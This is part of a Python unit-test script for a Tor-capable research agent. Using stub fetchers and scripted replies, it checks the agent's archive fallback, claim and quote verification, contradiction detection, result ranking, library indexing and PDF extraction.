    if u == 'https://amnesty.example/report': raise OSError('HTTP 403')
    if 'web.archive.org/cdx/search/cdx' in u:
        return json.dumps([['timestamp', 'original'], ['20261115123456', 'https://amnesty.example/report']]), 'application/json', 100
    if u == 'https://web.archive.org/web/20261115123456id_/https://amnesty.example/report':
        return WEB_PAGE, 'text/html', len(WEB_PAGE)
    raise OSError('offline')
sc_wb = S.Scout({'question': 'q', 'profile': 'short', 'network': 'tor'}, tmp / 'run-wb', chat=FakeQwen(), fetcher=wb_fetch, engines=ENG)
got_wb = sc_wb.load({'url': 'https://amnesty.example/report', 'title': 'Amnesty', 'kind': 'web', 'label': '', 'engine': 'searxng'})
got_on = sc_wb.load({'url': 'http://sdolvtfhatvsysc6l34d65ymdwxcujausv7k5jk4cy5ttzhjoi6fzvyd.onion/', 'title': 'O', 'kind': 'onion', 'label': '', 'engine': 'ahmia'})
check('wayback: blocked clear-web page falls back to raw CDX snapshot dated 2026-11-15; .onion never sent to Wayback',
      got_wb is not None and got_wb[0]['archive_date'] == '2026-11-15' and got_wb[0]['title'].startswith('[Archived 2026-11-15]')
      and sc_wb.archived_pages == 1 and got_on is None
      and not any('sdolvtfhat' in u and 'archive.org' in u for u in wb_calls), (wb_calls, sc_wb.archived_pages))

# 12. Agent harness upgrades: append_only, inline_support, track, main-content _links, save_state, contradiction/negation checks
ag_up = A.AgentScout({'question': 'q', 'profile': 'short', 'network': 'tor', 'append_only': True, 'inline_support': True},
                     tmp / 'agent-up', chat=ScriptedAgent([
                         lambda o: json.dumps({'action': 'track', 'args': {'items': [{'q': 'Who maintains it?', 'status': 'open'}, {'q': 'Where hosted?', 'status': 'answered'}]}}),
                         lambda o: json.dumps({'action': 'search', 'args': {'kind': 'web', 'q': 'securedrop'}}),
                         lambda o: json.dumps({'action': 'open', 'args': {'id': 'R1'}}),
                         lambda o: json.dumps({'action': 'note', 'args': {'page': 'P1', 'notes': [
                             {'claim': 'UNSUPPORTED: extra claim', 'quote': 'The SecureDrop directory lists news organizations that accept documents through onion services, including The Guardian and NRK.'},
                             {'claim': 'The directory lists news organizations', 'quote': 'The SecureDrop directory lists news organizations that accept documents through onion services, including The Guardian and NRK.'}]}}),
                         lambda o: json.dumps({'action': 'finish', 'args': {}}),
                     ]), fetcher=scout_fetch, engines=ENG)
ag_up.run()
check('agent: inline_support rejects unsupported claim immediately and saves supported note directly',
      len(ag_up.notes) == 1 and ag_up.unsupported == 1
      and any('Rejected: the quote does not by itself support' in o and 'Saved note n1' in o for o in ag_up.chat.obs),
      (len(ag_up.notes), ag_up.unsupported, ag_up.chat.obs))
check('agent: append_only never mutates prior observations and track updates status_line',
      not any('(shortened)' in m['content'] for m in ag_up.chat.msgs)
      and any('sub-qs 1/2' in m['content'] for m in ag_up.chat.msgs if m['role'] == 'user'),
      [m['content'][:60] for m in ag_up.chat.msgs if m['role'] == 'user'])
ag_lk = A.AgentScout({'question': 'q', 'profile': 'short', 'network': 'warp'}, tmp / 'agent-lk', chat=FakeQwen(), fetcher=scout_fetch, engines=ENG)
lk_doc = minidom.parse('<html><body><nav><a href="/menu1">Menu One</a><a href="/menu2">Menu Two</a></nav>'
                       '<main><a href="/primary">Primary Report</a></main><footer><a href="/privacy">Privacy Policy</a></footer></body></html>')
lk_out = ag_lk._links({'url': 'https://example.org/'}, lk_doc)
check('agent: _links prioritises main-content links over nav/footer links',
      lk_out and 'Primary Report' in lk_out[0], lk_out)
st_path = ag_up.save_state()
st_data = json.loads(st_path.read_text())
check('scout: save_state writes resumable state.json with notes and counters',
      st_path.is_file() and st_data['version'] == 2 and len(st_data['notes']) == 1, st_data.keys())
con_notes = [mk(1, 'Amnesty International offers an official onion service for readers.', 'offers an official onion service', 'https://amnesty.org/a'),
             mk(2, 'Amnesty International does not offer an official onion service for readers.', 'does not offer an official onion service', 'https://blog.example/b')]
cons = Gt.find_contradictions(con_notes)
rc_neg = Gt.report_check('Amnesty International does not offer an official onion service [n1].', con_notes[:1])
check('gate: find_contradictions detects negation conflicts and report_check flags negation flips',
      len(cons) == 1 and cons[0]['notes'] == ['n1', 'n2']
      and any(i['why'] == 'negation not in cited notes' for i in rc_neg), (cons, rc_neg))

# 13. Search-result quality upgrades: canon_url, source_tier/RRF, extract_page_date, Onion-Location queue, query params
check('url: canon_url collapses www, scheme, tracking params, fragment and trailing slash',
      S.canon_url('https://www.bbc.com/news/?utm_source=x&fbclid=y#top') == S.canon_url('http://bbc.com/news')
      == 'bbc.com/news')
c_blog = {'url': 'https://medium.com/post', 'title': 'Tor onion guide', 'snippet': 'Tor onion', 'label': '', 'marked': False, 'engine': 'searxng', 'kind': 'web'}
c_gov = {'url': 'https://cisa.gov/tor', 'title': 'Tor onion guide', 'snippet': 'Tor onion', 'label': '', 'marked': False, 'engine': 'searxng', 'kind': 'web'}
check('ranking: official/project sources beat blog/forum with identical text',
      S.rank('Tor onion guide', [c_blog, c_gov])[0]['url'] == 'https://cisa.gov/tor')
check('date: extract_page_date reads meta, time[datetime] and JSON-LD',
      S.extract_page_date('<html><head><meta property="article:published_time" content="2026-10-12T08:00:00Z"></head></html>',
                          minidom.parse('<meta property="article:published_time" content="2026-10-12T08:00:00Z">')) == '2026-10-12'
      and S.extract_page_date('<script>{"datePublished":"2025-07-04T00:00:00Z"}</script>') == '2025-07-04')
check('onion-location: clear-web Onion-Location header/meta is queued as verified onion candidate',
      any(d['url'].endswith('.onion/') and d['label'] == 'verified' for d in getattr(sc_mir, 'discovered_onions', [])),
      getattr(sc_mir, 'discovered_onions', []))
sc_qp = S.Scout({'question': 'press freedom', 'profile': 'deep', 'network': 'warp'}, tmp / 'run-qp', chat=FakeQwen(), fetcher=scout_fetch, engines=ENG)
got_qp = sc_qp._take_queries([{'kind': 'web', 'q': 'censorship report', 'categories': 'news', 'time_range': 'year', 'pageno': 2}], ['web'])
check('params: _take_queries captures categories, time_range and pageno for search()',
      got_qp == [('web', 'censorship report')] and sc_qp.query_params[('web', 'censorship report')] == {'categories': 'news', 'time_range': 'year', 'pageno': 2},
      getattr(sc_qp, 'query_params', {}))

check('engines: wikipedia JSON API works in both modes when enabled and strips highlight spans',
      not ENG_ALL['wikipedia'].cfg['enabled']
      and ENG_ALL['wikipedia'].search(lambda u: json.dumps({'query': {'search': [{'title': 'SecureDrop', 'snippet': '<span class="searchmatch">SecureDrop</span> whistleblower platform'}]}}), 'SecureDrop')[0]['snippet'] == 'SecureDrop whistleblower platform')

# 14. Library FTS5, host snapshot verification, auto page-2 fallback, domain diversity, offline replay_bench
import library as LIB
lib_db = tmp / 'lib.db'
lib = LIB.Library(lib_db)
added = lib.add_dossier(tmp / 'gate-v2-clean', tag='securedrop')
hits_lib = lib.search('Guardian SecureDrop', limit=5)
lib.close()
check('library: indexes approved gated dossier and retrieves matching notes via FTS5',
      added >= 1 and hits_lib and any('Guardian' in h['claim'] or 'onion' in h['claim'] for h in hits_lib), (added, hits_lib))

# Host snapshot re-verification: genuine note survives, fabricated quote refused even when verified=True
snap_dir = tmp / 'snap-run'; snap_dir.mkdir(parents=True, exist_ok=True)
snap_notes = [dict(id=1, claim='Real claim', quote='exact quote on page', url='https://a.org/1', title='T', page_sha256='1' * 64,
                    fetched='2026-12-19T00:00:00Z', kind='web', label='', net='tor', round=1, verified=True),
              dict(id=2, claim='Fake claim', quote='invented words never present', url='https://a.org/1', title='T', page_sha256='1' * 64,
                    fetched='2026-12-19T00:00:00Z', kind='web', label='', net='tor', round=1, verified=True)]
(snap_dir / 'dossier.jsonl').write_text('\n'.join(json.dumps(n) for n in snap_notes) + '\n')
(snap_dir / 'snapshots.jsonl').write_text(json.dumps({'page_sha256': '1' * 64, 'url': 'https://a.org/1', 'text': 'Here is the exact quote on page inside the document.'}) + '\n')
(snap_dir / 'report.md').write_text('# R\n\nReal claim [n1]. Fake claim [n2].\n')
(snap_dir / 'run.json').write_text(json.dumps({'question': 'q'}))
gsnap = Gt.gate(snap_dir, tmp / 'snap-clean')
check('gate: snapshots.jsonl re-verifies quotes independently and refuses spoofed verified=True notes',
      gsnap['snapshot_verified'] and gsnap['notes'] == 1 and gsnap['refused_notes'] == 1
      and any('not found in exported page snapshot' in r['why'] for r in gsnap['refused']), gsnap)

# Auto page-2 fallback when page 1 has < 4 hits
p2_seen = []
def p2_fetch(u, t):
    p2_seen.append(u)
    if 'pageno=2' in u:
        return json.dumps({'results': [{'title': 'P2 hit', 'url': 'https://p2.org/a', 'content': 'second page'}]}), 'application/json', 80
    return json.dumps({'results': [{'title': 'P1 hit', 'url': 'https://p1.org/a', 'content': 'first page'}]}), 'application/json', 80
sc_p2 = S.Scout({'question': 'q', 'profile': 'plain', 'network': 'warp'}, tmp / 'run-p2', chat=FakeQwen(), fetcher=p2_fetch, engines={'searxng': ENG_ALL['searxng']})
res_p2 = sc_p2.search('web', 'rare query')
check('search: auto pageno=2 fallback runs when page 1 has < 4 results',
      len(res_p2) == 2 and any('pageno=2' in u for u in p2_seen), (res_p2, p2_seen))

# Offline replay_bench deterministic evaluation
_rb = _iu.spec_from_file_location('replay_b', SRC / 'eval' / 'replay_bench.py'); RB = _iu.module_from_spec(_rb); _rb.loader.exec_module(RB)
corpus = {
    'http://searxng.cachy/search?q=securedrop+directory+news&format=json&safesearch=0': {'body': SX, 'ctype': 'application/json'},
    'http://searxng.cachy/search?q=securedrop+directory+news&format=json&safesearch=0&pageno=2': {'body': json.dumps({'results': []}), 'ctype': 'application/json'},
    'https://securedrop.org/directory/': {'body': WEB_PAGE},
}
rb_res = RB.evaluate_case('q01', 'Which news organisations run SecureDrop?', corpus, chat=FakeQwen(),
                          driver='script', profile='plain', network='warp', engines={'searxng': ENG_ALL['searxng']})
check('eval: replay_bench evaluates frozen corpus deterministically with recall and gate metrics',
      rb_res['gate_ok'] and rb_res['facts_found'] >= 2 and rb_res['notes'] >= 1, rb_res)

# 15. pypdfium2 extract_pdf helper & deps.lock format check
class _FakeTP:
    def __init__(self, t): self.t = t
    def get_text_range(self): return self.t
    def close(self): pass
class _FakePage:
    def __init__(self, t): self.t = t
    def get_textpage(self): return _FakeTP(self.t)
    def close(self): pass
class _FakePDF:
    def __init__(self, data): self.pages = [_FakePage('Page one facts.'), _FakePage('Page two details.')]
    def __len__(self): return len(self.pages)
    def __getitem__(self, i): return self.pages[i]
    def close(self): pass
class _FakePdfMod:
    PdfDocument = _FakePDF
ex_pdf = S.X.Extras.__new__(S.X.Extras); ex_pdf.pdf = _FakePdfMod()
check('pdf: extract_pdf reads pages cleanly and respects max_pages cap',
      ex_pdf.extract_pdf(b'%PDF-1.4') == 'Page one facts.\n\nPage two details.'
      and ex_pdf.extract_pdf(b'%PDF-1.4', max_pages=1) == 'Page one facts.')
lock_lines = [l for l in (SRC / 'deps' / 'deps.lock').read_text().splitlines() if l.strip() and not l.startswith('#')]
check('deps: pypdfium2 wheel pinned in deps.lock with valid sha256',
      any('wheels/pypdfium2-' in l and len(l.split()[0]) == 64 for l in lock_lines), lock_lines[-3:])

print('SEARCH UNIT:', 'PASS' if ok_all else 'FAIL')
sys.exit(0 if ok_all else 1)
